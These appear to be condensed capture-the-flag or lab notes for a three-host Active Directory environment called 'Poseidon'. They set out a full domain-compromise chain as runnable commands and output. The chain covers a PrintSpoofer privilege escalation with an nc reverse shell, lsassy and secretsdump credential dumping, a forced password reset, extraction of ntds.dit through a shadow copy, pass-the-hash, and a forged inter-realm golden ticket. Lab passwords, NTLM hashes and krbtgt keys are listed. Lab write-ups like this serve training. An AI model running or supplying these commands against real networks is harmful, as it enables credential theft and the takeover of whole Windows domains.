Here are concise notes for the Poseidon lab:

---

## Poseidon AD Lab — 192.168.170.161-163

**Hosts**

- .161 → DC01 (poseidon.yzx — parent domain)
- .162 → DC02 (sub.poseidon.yzx — child domain)
- .163 → GYOZA (sub.poseidon.yzx — workstation)

**Creds chain:** `Eric.Wallows:EricLikesRunning800` → lsassy → `lisa:LisaWayToGo456` → AllExtendedRights → `jackie:1q2w3e4r` → SeRestorePrivilege → ntds.dit dump → `Administrator NTLM:3bcdd818f7ec942ac91aa30d8db71927` → Golden Ticket → DC01 Admin

---

## GYOZA (.163)

**Access**

```bash
evil-winrm -i .163 -u Eric.Wallows -p EricLikesRunning800
# whoami /priv → SeImpersonatePrivilege enabled
```

**PrivEsc — PrintSpoofer**

```bash
.\PrintSpoofer64.exe -c "nc64.exe <LHOST> 4444 -e powershell"
# catch on rlwrap nc -nlvp 4444 → NT AUTHORITY\SYSTEM
```

**Post-Exploitation**

```bash
# Dump memory creds
nxc smb .163 -u eric.wallows -p EricLikesRunning800 -M lsassy
→ lisa:LisaWayToGo456

# secretsdump reveals DefaultPassword
impacket-secretsdump eric.wallows:EricLikesRunning800@.163
→ lisa:Impossible2Crack4.?

# BloodHound (SharpHound)
.\sharpHound.exe -c All
→ lisa has AllExtendedRights on jackie
→ jackie is in Backup Operators
```

---

## DC02 (.162)

**Lateral Movement**

```bash
# Force reset jackie's password via lisa (AllExtendedRights)
net rpc password "jackie" -U "sub.poseidon.yzx/lisa%LisaWayToGo456" -S .162

evil-winrm -i .162 -u jackie -p 1q2w3e4r
# SeRestorePrivilege + SeBackupPrivilege enabled
```

**PrivEsc — SeRestorePrivilege → ntds.dit dump**

```bash
# 1. Create diskshadow script (ine.txt)
set verbose on
set metadata C:\Windows\Temp\meta.cab
set context clientaccessible
set context persistent
begin backup
add volume C: alias ine
create
expose %ine% E:
end backup

# 2. Run diskshadow
diskshadow /s ine.txt   # shadows C: → exposes as E:

# 3. Copy ntds.dit via robocopy (bypass ACL)
robocopy /b e:\windows\ntds . ntds.dit

# 4. Save SYSTEM hive
reg save hklm\system system

# 5. Download both files
download ntds.dit
download system

# 6. Dump hashes offline
impacket-secretsdump -system system -ntds ntds.dit local
→ Administrator NTLM: 3bcdd818f7ec942ac91aa30d8db71927
→ krbtgt NTLM: 80f23a248d39b8cb93df3a4a2f4199a1
→ krbtgt AES256: b2304e451b53dc5e71c08ddd0fd06a3803d8f14243020fd46c80ad44ec75d2a2

# 7. PTH to DC02
evil-winrm -i .162 -u administrator -H 3bcdd818f7ec942ac91aa30d8db71927
```

---

## DC01 (.161) — Cross-Domain Golden Ticket

**Domain SIDs** (from `nltest /domain_trusts /v`)

- DC01 (parent): `S-1-5-21-1190331060-1711709193-932631991`
- DC02 (child): `S-1-5-21-4168247447-1722543658-2110108262`

**Forge inter-realm Golden Ticket**

```bash
# Using AES key + extra-sid -519 (Enterprise Admins of parent)
impacket-ticketer \
  -aesKey b2304e451b53dc5e71c08ddd0fd06a3803d8f14243020fd46c80ad44ec75d2a2 \
  -domain sub.poseidon.yzx \
  -domain-sid S-1-5-21-4168247447-1722543658-2110108262 \
  -extra-sid S-1-5-21-1190331060-1711709193-932631991-519 \
  Administrator

# Load ticket
export KRB5CCNAME=Administrator.ccache

# PSExec to parent DC using ticket
psexec.py sub.poseidon.yzx/Administrator@DC01.poseidon.yzx -k -no-pass
```

---

## Key Techniques Summary

| Technique                 | Tool                              | Purpose                       |
| ------------------------- | --------------------------------- | ----------------------------- |
| SeImpersonate abuse       | PrintSpoofer64                    | GYOZA → SYSTEM                |
| Memory dump               | nxc lsassy                        | Get lisa creds                |
| AllExtendedRights abuse   | net rpc password                  | Force reset jackie            |
| SeRestorePrivilege abuse  | diskshadow + robocopy             | Shadow copy ntds.dit          |
| ntds.dit offline dump     | impacket-secretsdump              | Get all DC02 hashes           |
| Pass the Hash             | evil-winrm -H                     | DC02 admin access             |
| Inter-realm Golden Ticket | impacket-ticketer -extra-sid -519 | Child → Parent DC pivot       |
| Kerberos ticket auth      | psexec.py -k -no-pass             | DC01 access via forged ticket |